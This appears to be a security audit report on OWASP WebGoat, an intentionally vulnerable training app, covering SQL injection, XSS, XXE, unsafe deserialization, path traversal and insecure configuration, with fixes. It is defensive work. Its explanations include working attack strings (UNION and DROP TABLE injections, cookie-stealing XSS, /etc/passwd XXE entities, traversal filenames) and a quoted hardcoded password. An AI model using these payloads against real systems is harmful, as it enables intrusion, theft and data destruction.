### [HIGH] Reversible obfuscation used in place of a cryptographic hash/MAC to protect cookie values
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-29`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```
    // PoC: weak encoding method

    private static final String SALT = RandomStringUtils.randomAlphabetic(10);
    ...
    public static String encode(final String value) {
      ...
      String encoded = value.toLowerCase() + SALT;
      encoded = revert(encoded);
      encoded = hexEncode(encoded);
      return base64Encode(encoded);
    }
```
- **Explanation**: The "encoding" applied to cookie values is a fully reversible transformation (lowercase → append secret salt → string reversal → hex → Base64). It provides no one-way protection and no integrity: an attacker who captures a single legitimately encoded cookie can decode it offline (Base64 → hex → reverse) to recover both the original value and the appended secret `SALT` (the last 10 characters of the reversed plaintext). With the salt known, the attacker can encode arbitrary values — e.g., substitute another user's name or role — and forge valid-looking cookies, defeating the mechanism entirely. A static salt generated once per deployment also means every encoded value leaks the same secret, and the transformation is deterministic, enabling offline brute-force/confirmation of guessed values. Correct fixes are a keyed MAC (HMAC) over the value plus random per-token entropy, or a proper authenticated session token — never reversible encoding of a static secret.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string concatenation in user-supplied `accountName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The HTTP request parameter `userid_6a` (line 44) is concatenated directly into the SQL statement and executed with `Statement.executeQuery()` (line 72) instead of a `PreparedStatement` with bound parameters. An attacker can close the quote and append arbitrary SQL, e.g. `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --`, to read data from other tables (`user_system_data` contains password hashes/cookies), bypass the lesson's `unionQueryChecker` regex (line 65, which is trivially bypassable with comments/encoding or stacked payloads), or trigger stacked/boolean-based injection depending on the driver. Impact: full read access to the application database as the lesson's DB user, including credential material.

### [LOW] Sensitive information disclosure in error and failure responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
(and similarly line 90: `return failed(this).output(sqle.getMessage() + YOUR_QUERY_WAS + query).build();`)
- **Explanation**: Raw exception messages (including SQL driver errors) and the fully constructed query — which embeds the attacker-controlled input — are returned verbatim in the HTTP response. This leaks internal class names, database schema details, and driver error text that help an attacker fingerprint the DBMS, enumerate table/column names via error-based injection, and refine exploits. Error details should be logged server-side and replaced with a generic message in responses.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-supplied request parameter `action_string` (bound to `POST /SqlInjection/attack10`) is concatenated directly into the SQL statement and executed with a plain `Statement` instead of a prepared statement with parameter binding. An attacker can close the quote and append arbitrary SQL, e.g. `action_string = "x'; DROP TABLE access_log; --"` or `"%' UNION SELECT ... --"`. The lesson's own success condition confirms exploitability: injecting `DROP TABLE access_log` makes the subsequent `SELECT * FROM access_log` fail, which the code interprets as success. Beyond defeating the lesson logic, the injection allows arbitrary statement execution against the backing database (data exfiltration via UNION-based injection, modification or destruction of tables), since the user input is fully trusted.

### [LOW] Reflected XSS via unescaped exception message in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78-82`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
.build();
```
- **Explanation**: The raw `SQLException` message is concatenated into the HTML response without output encoding. Because the exception is triggered by the attacker-controlled `action_string` (the database echoes unsanitized input in error messages, e.g. HSQLDB includes the offending literal in "unexpected token" errors), an attacker can craft input such as `x'<img src=x onerror=alert(1)>` that surfaces in the SQL error text and is rendered in the victim's browser, executing attacker-supplied JavaScript in the context of the WebGoat session (stored/reflective XSS against users viewing the lesson feedback).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unparameterized concatenation of `accountName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although `Login_Count` is bound via a PreparedStatement placeholder, the `userid` value (`accountName`, taken directly from the user-controlled `userid` request parameter at line 39) is concatenated into the SQL string before the statement is prepared. An attacker can supply e.g. `userid=1 OR 1=1` (or `userid=1 UNION SELECT ...`) to fully control the query, bypass the intended row-count restriction, dump arbitrary rows from `user_data`, and — depending on the underlying database and driver — execute stacked queries. The results are returned to the client (lines 75–84), making this an exploitable data-exfiltration vector. The entire value should have been parameterized (`... WHERE Login_Count = ? and userid = ?`) and bound with `query.setInt(1, count); query.setInt(2, userid)` (or validated as an integer).

### [MEDIUM] Reflected XSS through user input echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "Could not parse: "
        + login_count
        + " to a number"
        + "<br> Your query was: "
        + queryString.replace("?", login_count))
.build();
```
- **Explanation**: The raw user-supplied `login_count` (and, through `queryString`, the un-sanitized `accountName`) is embedded verbatim into the response output together with HTML markup (`<br>`), indicating the output is rendered as HTML on the client. A request such as `login_count=<img src=x onerror=alert(document.cookie)>` causes the payload to be reflected into the victim's browser in the failure/success output paths (lines 61, 82, 90, 97, 104, 114). An attacker can craft a link that, when opened by an authenticated user, executes script in the application's origin, enabling session theft or actions on behalf of the victim. All echoed input must be HTML-encoded before being placed in the response.

### [LOW] Verbose SQL error messages disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException sqle) {

  return failed(this)
      .output(
          sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
      .build();
```
- **Explanation**: Raw `SQLException` messages (and exception messages from the outer catch at line 107, including the class name) are returned directly to the user. Database error text typically reveals table names, column names, driver details, and fragments of the SQL statement, which helps an attacker refine SQL injection payloads and fingerprint the backend. Errors should be logged server-side and replaced with a generic message in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed via a raw `Statement`. An attacker can break out of the string literal (e.g. `name = Smith' OR '1'='1' --`) to bypass the `auth_tan` authentication check and dump arbitrary rows from the `employees` table, or append additional statements/unions depending on the driver, leading to full disclosure of the database contents reachable by this connection. The query should use a `PreparedStatement` with bound parameters.

### [MEDIUM] Reflected/stored XSS via unescaped query results and exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89,95,118`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
```java
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Database column values returned by the (injectable) query and raw `SQLException` messages are concatenated into HTML without any output encoding and returned in the endpoint response, which the client renders as HTML. An attacker who can control data stored in the table (e.g. via the same SQL injection, or via the `log()` insert path) or who can shape the SQL error message (e.g. via a crafted injection causing an error containing their payload) can execute arbitrary JavaScript in the victim's browser session (`<script>` payload stored in a row, then rendered by `generateTable`). All dynamic values echoed into HTML should be HTML-escaped (e.g. OWASP Encoder `encodeForHtml`) before being placed in the response.

### [LOW] Weak sanitization in audit-log query construction (second-order SQL injection risk)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131-142`
- **CWE**: CWE-89
- **Evidence**:
```java
public static void log(Connection connection, String action) {
  action = action.replace('\'', '"');
  ...
  String logQuery =
      "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
  ...
  statement.executeUpdate(logQuery);
```
- **Explanation**: The `action` string (which embeds the attacker-controlled `name`/`auth_tan` values) is inserted into a second SQL statement built by string concatenation. The only defense is replacing single quotes with double quotes, which is not proper parameterization — it corrupts data (all quotes become `"`) and relies on dialect-specific behavior of double quotes (in HSQLDB they denote identifiers; in MySQL default mode they are string delimiters, changing semantics). Any driver/database where the replacement does not fully neutralize the quote context, or where other metacharacters matter, would allow injection into the `access_log` table. This statement should also use a `PreparedStatement` with a bound parameter.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55` (executed at line 65)
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed via `statement.execute()`, which allows arbitrary stacked/modified statements (e.g., `name = Smith'; UPDATE employees SET salary = 999999 WHERE auth_tan = '3SL99A' --`). An unauthenticated-to-the-DB attacker can modify, delete, or exfiltrate data in the `employees` table (the lesson goal here is exactly to tamper with salary data). Even though this is an intentionally vulnerable training lesson, the code as written is exploitable: the fix is parameterized queries via `PreparedStatement`. Note the transaction does not mitigate this — the attacker-controlled payload is committed whenever the success condition is met.

### [MEDIUM] Reflected XSS via raw SQL exception message in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:86-88`
- **CWE**: CWE-79
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
```
- **Explanation**: The raw `SQLException` message is concatenated into an HTML fragment and returned in the response body without HTML encoding. Since the exception message frequently echoes attacker-controlled input (e.g., HSQLDB syntax errors include the offending statement text built from `name`/`auth_tan`), an attacker can craft input such as `name=<script>alert(document.cookie)</script>` that produces a SQL error containing the payload, which is then reflected unescaped into the page rendered in the victim's browser. This enables reflected XSS (session/cookie theft, CSRF-style actions) against users who click a crafted link to `/SqlInjection/attack9`. The message should be HTML-escaped (or the raw exception detail should not be returned to the client at all, to also avoid information disclosure of SQL internals).

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Unsafe XStream deserialization of user-controlled XML (arbitrary object instantiation / RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is passed directly to `XStream.fromXML()` without any security framework being configured (no `XStream.addPermission(...)` / `allowTypes` restrictions). XStream by default allows the instantiation of arbitrary classes reachable from the classpath via crafted XML (e.g., dynamic proxy / `EventHandler`-based gadget chains as in CVE-2013-7285, which the code itself references). An attacker can POST a malicious XML document such as a sorted-set/proxy gadget invoking `java.lang.ProcessBuilder` or `Runtime.exec` to achieve remote code execution on the server, or instantiate arbitrary types to cause DoS or further deserialization abuse. The string sanitization performed before parsing (removing `+`, `\r`, `\n`, `> `, ` <`) does not mitigate this in any way — it merely normalizes whitespace and does not restrict which classes XStream may instantiate. Even though the endpoint is a deliberately vulnerable lesson (the success condition is detecting a non-`ContactImpl` object), the deserialization sink itself is a real, exploitable RCE primitive reachable by any authenticated user of the endpoint.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unvalidated `field1` echoed into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string without any output encoding and returned in the `AttackResult` output, which the client renders as HTML. An attacker who can induce a victim to submit (or click a link to) `/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<script>alert(document.cookie)</script>&field2=x` achieves arbitrary JavaScript execution in the victim's session context (cookie theft, session hijacking, actions on behalf of the user).

The only "defense" is a denylist regex (`XSS_PATTERN`, lines 31–34) that is trivially bypassable — it only matches the literal form `<script>alert(...)</script>` and does not catch event-handler payloads (`<img src=x onerror=alert(1)>`), SVG/math vectors, encoded variants, or tags with attributes. Notably, the regex check is applied to `field2` (line 52) but deliberately *not* enforced as a rejection condition for `field1` — a matching `field1` is treated as the lesson's success condition and still reflected into the output (lines 74–86), so the filter provides no protection at all for the reflected value. Any input validation based on a blocklist regex rather than context-aware output encoding (e.g., OWASP Java Encoder / `HtmlUtils.htmlEscape`) is insufficient to prevent XSS.

Note: this endpoint is part of the WebGoat training platform where the flaw is intentional for the lesson; in any production codebase this would be a directly exploitable reflected XSS requiring output encoding of `field1` before interpolation into HTML.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled request body (`@RequestBody String commentStr`) and passes it directly to the XML parser with the security flag set to `false` (i.e., external entities/DTD processing is *not* disabled — the boolean parameter controls whether XXE protections are applied, as this is the blind-XXE lesson sink). An attacker can submit a crafted XML comment containing an external entity, e.g. `<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file://.../XXE/<user>/secret.txt">]>` or a remote DTD hosted on WebWolf, causing the server to resolve the entity and exfiltrate the contents of local files (including the per-user `secret.txt` written at line 61) to an attacker-controlled endpoint (blind XXE / out-of-band data exfiltration). The parsed content is then reflected back via `comments.addComment(...)`, enabling both in-band and out-of-band file disclosure. Impact: arbitrary local file read on the server as the WebGoat process user, and potential SSRF via `http://` entity URLs.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection when security flag is disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The `XMLInputFactory` is created with default settings, and the hardening properties (`ACCESS_EXTERNAL_DTD`, `ACCESS_EXTERNAL_SCHEMA`) are only applied when `securityEnabled` is `true` (the code comment itself admits this is "disabled for now"). When called with `securityEnabled == false`, the parser processes DTDs and resolves external entities, so any user-supplied XML string passed to `parseXml` can contain a malicious DOCTYPE/entity declaration such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` or an `http://` URL. The attacker can exfiltrate local files from the server (e.g., by embedding the resolved entity in the returned `Comment` content, which is then displayed back in the comment list), perform SSRF against internal services, or cause a denial of service via entity expansion ("billion laughs"). The fix is to unconditionally set `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` to empty strings (and ideally also disable DTD support entirely via `SUPPORT_DTD`, `false`), regardless of the `securityEnabled` flag.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via user-supplied XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
      if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
        try {
          Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled XML request body and parses it with `comments.parseXml(commentStr, false)`. The `false` argument disables secure processing (external entities/DTDs are not disabled), so an attacker authenticated to the application can submit a payload such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>` with header `Content-Type: application/xml`. The resolved entity content is reflected back: on success it appears in the stored comment text, and on parse errors the full exception stack trace (including the resolved entity/URI) is returned in the response `output`. This enables arbitrary local file read, internal SSRF (`http://` entities against internal services), and potential denial of service via entity expansion ("billion laughs"). Impact is disclosure of sensitive files (configuration, credentials) and pivoting to internal network resources.

### [LOW] Verbose exception stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: Any exception raised while parsing the user-supplied XML is caught and its full stack trace is embedded in the HTTP response. This leaks internal implementation details (class names, library versions, file system paths, and — in combination with the XXE above — resolved external entity contents) to the attacker, aiding further exploitation.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts a raw, attacker-controlled XML string (`@RequestBody String commentStr`) and parses it with external entity processing enabled (the `false` flag passed to `parseXml` disables the hardened/secure parsing mode; the lesson's own sample DTD at lines 83–88 confirms external entities and `file:`/`http:` SYSTEM entities are resolvable). An attacker can POST a crafted XML document containing a DTD that declares external entities, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`, and have the entity's content embedded in the parsed `Comment`. The resolved content is then stored via `addComment` and rendered back in the comments list, giving both in-band file disclosure (reading arbitrary local files such as `/etc/passwd`, application configuration files with secrets) and out-of-band exfiltration / SSRF via `http://` entities (as demonstrated by the `send` entity in the sample DTD that submits file contents to an attacker-controlled URL). Impact: arbitrary local file read from the server, internal network requests (SSRF), and potential denial of service via entity expansion ("billion laughs").

### [LOW] Full internal stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:59-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception thrown while parsing the attacker-supplied XML (including parser errors revealing internal entity resolution attempts, file paths, class names, and library versions) is converted into a full stack trace and returned verbatim in the HTTP response body. An attacker can use these detailed error messages to fingerprint the XML parser and JDK version, discover internal file system paths, and refine XXE payloads (e.g., distinguishing "file not found" from "permission denied" when probing local files), facilitating further exploitation.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via unsanitized filename in file upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22 (also CWE-434 Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (it comes from the `filename` attribute in the multipart request and is never validated or normalized). `Path.resolve()` does not confine the result to `destinationDir`: a filename such as `../../../../etc/cron.d/pwn` or `../../../webapps/app/shell.jsp` resolves outside the per-user upload directory. An authenticated attacker can therefore **write (or silently overwrite, via `Files.deleteIfExists`) arbitrary files anywhere the WebWolf process has permissions**, including other users' upload directories, application configuration files, or startup scripts — potentially leading to remote code execution. There is also no restriction on file extension or content type, so dangerous file types (e.g. `.jsp`, `.html` for stored XSS via the file-serving endpoint) can be uploaded.

### [LOW] Server filesystem path disclosed via unauthenticated-style endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the raw configured filesystem location of the file server to any caller that can reach it. This leaks internal server paths, which lowers the barrier for the path-traversal attack above (the attacker learns the exact base directory to traverse from) and aids further reconnaissance.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] User-uploaded files exposed directory-wide without per-user access control
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-862 (Missing Authorization) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` resource handler maps the entire `webwolf.fileserver.location` directory to a publicly resolvable URL path. All files uploaded by *any* user of WebWolf (via the file-server upload endpoint, which writes into this same directory) are served from this single flat location. There is no per-user scoping or authorization check on the resource handler, so any authenticated user can retrieve files uploaded by other users simply by requesting `/files/<filename>` (filenames are typically predictable or enumerable). Additionally, Spring MVC `HandlerInterceptor`s such as the registered `UserInterceptor` do not apply to `ResourceHttpRequestHandler` mappings, so user-context tracking is silently bypassed for all `/files/**` requests. An attacker can exploit this to read other users' uploaded payloads/documents, defeating the expectation that uploaded content is only accessible to its owner.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Use of NoOpPasswordEncoder stores/compares passwords in plaintext
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916 (Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are matched as raw strings. Any user account created via `UserService` is persisted (or compared) in plaintext, so a database leak, backup, or log exposure directly reveals every user's credentials. Since users reuse passwords across sites, this has impact beyond WebWolf itself. Spring Security explicitly marks this class as deprecated and for testing only; a `BCryptPasswordEncoder` (or similar adaptive hash) should be used instead.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any state-changing request — including the unauthenticated `POST /files` and `POST /requests` endpoints permitted at line 44, and authenticated actions such as password reset flows — can be forged by a malicious third-party page the victim visits while holding a valid `WEBWOLFSESSION` cookie. An attacker can upload files into a victim's WebWolf mailbox, trigger password-reset emails, or perform any authenticated POST action without the user's consent. Session cookies should be `SameSite`-restricted and CSRF protection enabled (or token-exempted only for the deliberately CSRF-free lesson endpoints).

### [MEDIUM] Unauthenticated file upload and file access endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: `GET /fileupload/**` and `GET /files/**` are reachable without any authentication, and `POST /files` allows anonymous uploads. An unauthenticated attacker can upload arbitrary content to the server (subject to the upload controller's own checks) and retrieve files belonging to other users if filenames are guessable or enumerable. Combined with the disabled CSRF, this also gives attackers a CSRF-free vector to plant files in victims' mailboxes. If these endpoints must stay open for the mail/landing lessons, the file-serving logic must strictly scope reads to the requesting (or anonymous) owner's directory and validate uploads — as configured here, access control relies entirely on the (unseen) controllers.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Stack traces disclosed to clients on errors
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, Spring Boot's error handling returns full Java stack traces in the HTTP error response body for every client (not just browsers with `server.error.include-stacktrace=on-param`). An attacker probing the application receives exact class names, library versions, file paths, and potentially sensitive values that were on the stack, which materially aids exploitation of other bugs (e.g., identifying vulnerable dependency versions or internal layout) and violates information-exposure best practice. This is a production configuration file, not a test profile.

### [MEDIUM] Sensitive actuator endpoints exposed over the web
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over HTTP. Unless separately locked down (no such restriction appears in this configuration), an unauthenticated attacker who can reach the server can enumerate the full application configuration — datasource URLs, OAuth client configuration, keystore locations, internal hostnames/ports, and feature flags. Depending on the Boot version and `show-values` settings, property values (including credentials such as the OAuth client secret or keystore password) may be returned verbatim. Combined with `management.endpoint.health.show-details=always` (line 81), which discloses database and component health details, this gives an attacker significant reconnaissance data for further attacks.

### [MEDIUM] TLS disabled by default; application served over cleartext HTTP
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: TLS is off unless the operator explicitly sets `WEBGOAT_SSLENABLED=true`, so the application (including the session cookie used for authentication) is served over plaintext HTTP by default (see also the `http://` URLs advertised at lines 47, 52, 57). Any credentials, lesson submissions, and session tokens transit the network unencrypted and are vulnerable to interception/session hijacking by a network-adjacent attacker.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the hardcoded value `password` for the keystore bundled in the classpath (`goatkeystore.pkcs12`, line 13). Anyone with access to the shipped artifact knows the private-key password, so if TLS is enabled with defaults, an attacker who obtains the keystore file (e.g., via path traversal, backup exposure, or source access) can extract the server's private key and impersonate the service. The password should be supplied exclusively via a secret-management mechanism with no insecure default.

### [LOW] Default OAuth client credentials baked into configuration
- **File**: `src/main/resources/application-webgoat.properties:84`
- **CWE**: CWE-798
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The GitHub OAuth client falls back to the literal values `dummy`/`dummy` when environment variables are unset. If the OAuth login flow is enabled in a deployment where the operator forgot to set the variables, the application runs with known, guessable credentials, and misconfigured/failed OAuth redirects can leak the client secret in outbound token-exchange errors. Secrets should have no default value so startup fails loudly instead of silently running with placeholder credentials.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `login` endpoint is embedded directly in client-side JavaScript, which is delivered to every browser and trivially retrievable by anyone viewing the page source, JS bundles, or proxying traffic. Any attacker can extract the secret `bm5nhSkxCXZkKRy4` and authenticate as the user (e.g., `Jerry`) directly against `JWT/refresh/login`, bypassing any intended authentication flow and obtaining valid access/refresh tokens. Credentials must never be shipped to the client; authentication should be performed server-side or with user-supplied secrets.

### [MEDIUM] JWT access and refresh tokens stored in localStorage, enabling token theft via XSS
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
